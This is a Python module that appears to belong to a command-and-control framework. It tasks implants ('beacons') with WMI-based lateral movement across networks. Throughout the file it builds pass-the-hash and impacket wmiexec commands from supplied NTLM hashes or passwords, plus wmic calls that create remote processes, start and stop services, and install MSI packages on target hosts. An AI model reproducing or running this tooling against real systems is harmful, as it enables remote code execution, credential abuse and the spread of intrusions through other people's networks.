"""
WMI Execution — Execute commands over WMI
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class WMIExec:
    """
    WMI execution module
    
    Methods:
    - Execute commands over WMI
    - WMI query
    - WMI process creation
    - Pass-the-hash support
    """
    
    @staticmethod
    def execute(implant_id: str, target: str, command: str,
                username: Optional[str] = None, password: Optional[str] = None,
                hash_value: Optional[str] = None) -> Optional[int]:
        """
        Execute command over WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'pth-wmiexec.py {username or "Administrator"}@{target} -hashes :{hash_value} "{command}"'
            )
        elif username and password:
            return manager.add_task(
                implant_id,
                f'wmiexec.py {username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'wmic /node:{target} process call create "{command}"'
            )
    
    @staticmethod
    def execute_impacket(implant_id: str, target: str, command: str,
                         username: str = "Administrator", password: Optional[str] = None,
                         hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute using impacket's wmiexec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username
            password: Password
            hash_value: NTLM hash
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'wmiexec.py {domain}/{username}@{target} -hashes :{hash_value} "{command}"'
            )
        elif password:
            return manager.add_task(
                implant_id,
                f'wmiexec.py {domain}/{username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'wmiexec.py {domain}/{username}@{target} "{command}"'
            )
    
    @staticmethod
    def query(implant_id: str, target: str, query: str,
              username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Execute WMI query
        
        Args:
            implant_id: Beacon ID
            target: Target system
            query: WMI query
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'wmic /node:{target} /user:{username} /password:{password} {query}'
            )
        else:
            return manager.add_task(
                implant_id,
                f'wmic /node:{target} {query}'
            )
    
    @staticmethod
    def create_process(implant_id: str, target: str, command: str,
                       username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Create process via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'process call create "{command}"',
            username, password
        )
    
    @staticmethod
    def list_processes(implant_id: str, target: str,
                       username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        List processes via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            'process list brief',
            username, password
        )
    
    @staticmethod
    def get_service(implant_id: str, target: str, service: str,
                    username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Get service info via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            service: Service name
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'service where name="{service}" get /format:list',
            username, password
        )
    
    @staticmethod
    def start_service(implant_id: str, target: str, service: str,
                      username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Start service via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            service: Service name
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'service where name="{service}" call startservice',
            username, password
        )
    
    @staticmethod
    def stop_service(implant_id: str, target: str, service: str,
                     username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Stop service via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            service: Service name
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'service where name="{service}" call stopservice',
            username, password
        )
    
    @staticmethod
    def install_msi(implant_id: str, target: str, msi_path: str,
                    username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Install MSI via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            msi_path: MSI file path
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'product call install {{"PackageLocation"="{msi_path}"}}',
            username, password
        )
    
    @staticmethod
    def uninstall_msi(implant_id: str, target: str, product_code: str,
                      username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Uninstall MSI via WMI
        
        Args:
            implant_id: Beacon ID
            target: Target system
            product_code: MSI product code
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        return WMIExec.query(
            implant_id, target,
            f'product where identifyingnumber="{product_code}" call uninstall',
            username, password
        )
    
    @staticmethod
    def check_access(implant_id: str, target: str, username: Optional[str] = None,
                     password: Optional[str] = None) -> bool:
        """
        Check WMI access to target
        
        Args:
            implant_id: Beacon ID
            target: Target system
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            True if access successful
        """
        task_id = WMIExec.list_processes(implant_id, target, username, password)
        if not task_id:
            return False
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            return "Access denied" not in result[0][0]
        return False
